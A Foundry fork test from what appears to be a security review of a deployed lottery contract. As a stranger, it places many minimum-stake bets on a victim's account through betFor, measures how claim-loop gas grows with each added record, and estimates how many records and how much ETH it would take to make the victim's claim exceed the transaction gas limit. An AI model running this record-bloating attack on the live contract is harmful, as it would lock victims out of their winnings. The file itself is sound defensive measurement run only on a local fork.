// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";

/// @notice Fork test for open question Q-3 in slvr-analysis.md ("record bloat on a victim's account").
///
/// Question being measured: anyone can call `betFor` to place a bet on someone else's account, and
/// a bet on a NEW set of squares adds a NEW stake record to that account's list for the round.
/// A claim later loops over every record the account holds (BettorLib.amountOn, then clearOn).
/// So: how much gas does that loop cost per record, how much gas does ADDING the next record cost
/// (the attacker's side, because addStake scans the list too), and how many records would it take
/// for a claim to need more gas than one transaction can use?
///
/// What this test does NOT do: it never resolves a round or runs a real claim (that would need a
/// valid drand beacon). It measures the two loops that exist on the live contract and then
/// extrapolates. The claim figure is therefore an ESTIMATE built from a measured number.
///
/// Everything runs on a LOCAL copy (fork) of the chain. Test ETH is free there, and nothing is ever
/// sent to the real network. No keys are used.

interface ILottery {
    function currentRoundId() external view returns (uint256);
    function roundStart(uint256 roundId) external view returns (uint256);
    function minBetPerSquare() external view returns (uint256);
    function ACCOUNT_DEPOSIT() external view returns (uint256);
    function paused() external view returns (bool);
    function betFor(uint256 roundId, address beneficiary, uint8[] calldata squares, uint256[] calldata amounts)
        external
        payable;
    function getUserBet(uint256 roundId, uint8 square, address bettor) external view returns (uint256);
}

contract Q3_RecordBloat is Test {
    uint8 constant GRID = 25;

    ILottery lottery;
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    uint256 round;
    uint256 minBet;
    uint256 deposit;

    uint256 nextMask = 1; // each mask is a distinct set of squares, so each one is a new record
    bool opened; // the first bet for a new account also pays the one-time account deposit
    uint256 ethSpent;

    function setUp() public {
        // Fork the live chain at its latest block. RPC must be set in your shell.
        vm.createSelectFork(vm.envString("RPC"));
        lottery = ILottery(vm.parseAddress("0xa1e5213505772B195FD7AE3b4a6b27B58Cf72A3D"));
        require(!lottery.paused(), "lottery is paused");

        // Use the NEXT round, which nobody has touched yet, and move the fork's clock one second
        // into its betting window so betFor accepts bets.
        round = lottery.currentRoundId() + 1;
        vm.warp(lottery.roundStart(round) + 1);

        minBet = lottery.minBetPerSquare();
        deposit = lottery.ACCOUNT_DEPOSIT();
        vm.deal(attacker, 1_000_000 ether);
    }

    // ---------------------------------------------------------------- helpers

    /// Squares and amounts for one bet that covers exactly the squares set in `mask`, every one at
    /// the minimum allowed amount (the cheapest way to make a record).
    function _fromMask(uint256 mask) internal view returns (uint8[] memory sq, uint256[] memory am, uint256 total) {
        uint256 k;
        for (uint8 s = 0; s < GRID; s++) {
            if ((mask >> s) & 1 == 1) k++;
        }
        sq = new uint8[](k);
        am = new uint256[](k);
        uint256 j;
        for (uint8 s = 0; s < GRID; s++) {
            if ((mask >> s) & 1 == 1) {
                sq[j] = s;
                am[j] = minBet;
                j++;
            }
        }
        total = k * minBet;
    }

    /// The attacker, a stranger, places one more bet ON THE VICTIM'S ACCOUNT, on a set of squares the
    /// victim's list has not seen yet. Returns the gas that call used, measured with cold storage
    /// (the situation of a real transaction).
    function _addOneRecord() internal returns (uint256 gasUsed) {
        (uint8[] memory sq, uint256[] memory am, uint256 total) = _fromMask(nextMask++);
        uint256 value = total + (opened ? 0 : deposit);
        opened = true;
        ethSpent += total;

        vm.cool(address(lottery)); // forget which storage slots were already touched in this test
        vm.prank(attacker);
        uint256 g = gasleft();
        lottery.betFor{value: value}(round, victim, sq, am);
        gasUsed = g - gasleft();
    }

    /// Gas for the loop a claim starts with: BettorLib.amountOn over all of the victim's records.
    /// getUserBet runs that same loop. Measured with cold storage.
    function _loopGas() internal returns (uint256 gasUsed) {
        vm.cool(address(lottery));
        uint256 g = gasleft();
        lottery.getUserBet(round, 0, victim);
        gasUsed = g - gasleft();
    }

    /// The least ETH an attacker could spend to create `n` distinct records: use the smallest square
    /// sets first (25 single squares, then 300 pairs, then 2300 triples, ...), one minBet per square.
    function _cheapestCostWei(uint256 n) internal view returns (uint256 cost) {
        uint256 c = 1; // C(25, 0)
        uint256 remaining = n;
        for (uint256 p = 1; p <= GRID && remaining > 0; p++) {
            c = (c * (GRID - p + 1)) / p; // C(25, p)
            uint256 take = remaining < c ? remaining : c;
            cost += take * p * minBet;
            remaining -= take;
        }
    }

    // ------------------------------------------------------------------ test

    function test_Q3_gasGrowsWithRecordCount() public {
        uint256[5] memory stages = [uint256(25), 100, 300, 600, 1000];
        uint256[5] memory loopGas;
        uint256[5] memory addGas;

        console2.log("minBetPerSquare (wei):", minBet);
        console2.log("block.gaslimit reported by the fork (may not be the real per-tx cap):", block.gaslimit);

        uint256 n;
        for (uint256 i = 0; i < stages.length; i++) {
            while (n < stages[i] - 1) {
                _addOneRecord();
                n++;
            }
            addGas[i] = _addOneRecord(); // measure the record that brings the list to stages[i]
            n++;
            loopGas[i] = _loopGas();
            console2.log("records:", n);
            console2.log("  gas to ADD this record (attacker):", addGas[i]);
            console2.log("  gas for the claim's first loop (victim):", loopGas[i]);
        }

        // Someone who is not the victim really did put bets on the victim's account.
        assertGt(lottery.getUserBet(round, 0, victim), 0, "stranger could not bet for the victim");
        // The loop gets more expensive as records are added.
        assertGt(loopGas[4], loopGas[0], "loop cost did not grow");

        // Gas per extra record, from the first and last stages.
        uint256 dn = stages[4] - stages[0];
        uint256 slopeLoop = (loopGas[4] - loopGas[0]) / dn;
        uint256 slopeAdd = (addGas[4] - addGas[0]) / dn;
        // clearOn re-reads each record (warm, ~0.2k) and rewrites the mask of every record that covers
        // the winning square (up to ~2.9k each). These two constants are an estimate, not measured.
        uint256 slopeClaimLow = slopeLoop + 200;
        uint256 slopeClaimHigh = slopeLoop + 200 + 2_900;

        console2.log("gas per extra record, first loop:", slopeLoop);
        console2.log("gas per extra record, adding one:", slopeAdd);
        console2.log("estimated gas per record in a whole claim, low/high:", slopeClaimLow, slopeClaimHigh);

        uint256 limit = vm.envOr("TX_GAS_LIMIT", uint256(30_000_000));
        console2.log("assumed per-transaction gas limit (set TX_GAS_LIMIT to change):", limit);
        console2.log("records at which ONE add would reach the limit (attacker's cap):", limit / slopeAdd);
        console2.log("records at which a claim would reach the limit, high/low:", limit / slopeClaimHigh, limit / slopeClaimLow);

        uint256 nBrick = limit / slopeClaimHigh;
        console2.log("cheapest attacker cost for that many records (wei):", _cheapestCostWei(nBrick));
        console2.log("ETH actually spent by this test on", n, "records (wei):", ethSpent);
    }
}
